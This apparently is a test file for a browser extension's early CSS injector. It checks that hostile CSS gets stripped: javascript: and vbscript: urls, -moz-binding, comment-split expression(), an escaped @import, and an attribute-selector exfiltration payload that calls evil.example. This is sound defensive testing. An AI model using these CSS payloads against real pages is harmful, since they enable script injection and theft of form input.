// early.js is the document_start FOUC-killer: it injects a saved recipe's injectCSS
// BEFORE first paint, through a self-contained local mirror of shared/dsl.js's
// neutralizeCss. The file's own contract says that mirror "must never be weaker than
// the saved value". These tests load early.js in jsdom (fallback storage path) and
// assert the injected <style> is neutralized to parity on the token-level removals.
import test from 'node:test';
import assert from 'node:assert';
import { createRequire } from 'node:module';
import { JSDOM } from 'jsdom';

const require = createRequire(import.meta.url);
const EARLY_PATH = require.resolve('../extension/src/early.js');

// Load early.js against a fresh jsdom with a stored recipe carrying `css`, and
// return the textContent of the <style> it injects (or null).
function injectEarly(css) {
  const dom = new JSDOM('<!doctype html><html><head></head><body></body></html>', { url: 'https://e.com/' });
  const w = dom.window;
  global.window = w;
  global.document = w.document;
  global.location = w.location;
  const recipes = { 'https://e.com': { enabled: true, transform: { ops: [{ op: 'injectCSS', css }] } } };
  global.chrome = {
    runtime: { lastError: null },
    storage: { local: { get: (_key, cb) => cb({ 'morph:recipes': recipes }) } },
  };
  delete require.cache[EARLY_PATH];
  require(EARLY_PATH); // IIFE runs the (synchronous, mocked) storage read + injection
  const style = w.document.querySelector('style[data-morph-early="1"]');
  return style ? style.textContent : null;
}

test('early.js injects benign injectCSS unchanged', () => {
  const out = injectEarly('body { background: #111; color: #eee; }');
  assert.ok(out && out.includes('#111') && out.includes('#eee'), String(out));
});

test('early.js strips @import, javascript: url and </style (existing parity)', () => {
  const out = injectEarly('@import url(x); a{background:url(javascript:alert(1))} </style>');
  assert.ok(!/@import/i.test(out), out);
  assert.ok(!/javascript\s*:/i.test(out), out);
  assert.ok(!/<\/style/i.test(out), out);
});

test('early.js neutralizes -moz-binding (parity with canonical)', () => {
  const out = injectEarly('a { -moz-binding: url(evil.xml#x); }');
  assert.ok(!/-moz-binding\s*:/i.test(out), 'must neutralize -moz-binding, got: ' + out);
});

test('early.js neutralizes dangerous url() schemes beyond javascript:', () => {
  for (const scheme of ['vbscript:msgbox(1)', 'mocha:x', 'livescript:x', 'data:text/html,zz']) {
    const out = injectEarly('div { background: url(' + scheme + '); }');
    const head = scheme.split(':')[0];
    assert.ok(!new RegExp(head + '\\s*:', 'i').test(out), scheme + ' -> ' + out);
  }
});

// Parity with the hardened canonical: the mirror must not be weaker on
// comment/whitespace-split tokens, CSS-escaped @import, or external url().
test('early.js neutralizes comment-split expression() (parity)', () => {
  const out = injectEarly('a{width:expr/**/ession(alert(1))}');
  assert.ok(!/expression\s*\(/i.test(out.replace(/\/\*[\s\S]*?\*\//g, '')), 'comment-split expression: ' + out);
});

test('early.js neutralizes CSS-escaped @import (\\69 mport)', () => {
  const out = injectEarly('@\\69 mport url(https://evil.example/x.css);');
  // must not leave a live external @import (escaped or not)
  assert.ok(!/evil\.example/i.test(out), 'escaped @import leaked external fetch: ' + out);
});

test('early.js neutralizes external https url() exfil channel', () => {
  const out = injectEarly('input[value^="a"]{background:url(https://evil.example/x?c=a)}');
  assert.ok(!/evil\.example/i.test(out), 'external exfil url leaked: ' + out);
});

test('early.js neutralizes protocol-relative url()', () => {
  const out = injectEarly('a{background:url(//evil.example/x)}');
  assert.ok(!/evil\.example/i.test(out), 'protocol-relative url leaked: ' + out);
});

test('early.js preserves benign relative url()', () => {
  const out = injectEarly('a{background:url(/logo.png)}');
  assert.ok(/logo\.png/.test(out), 'relative url wrongly stripped: ' + out);
});
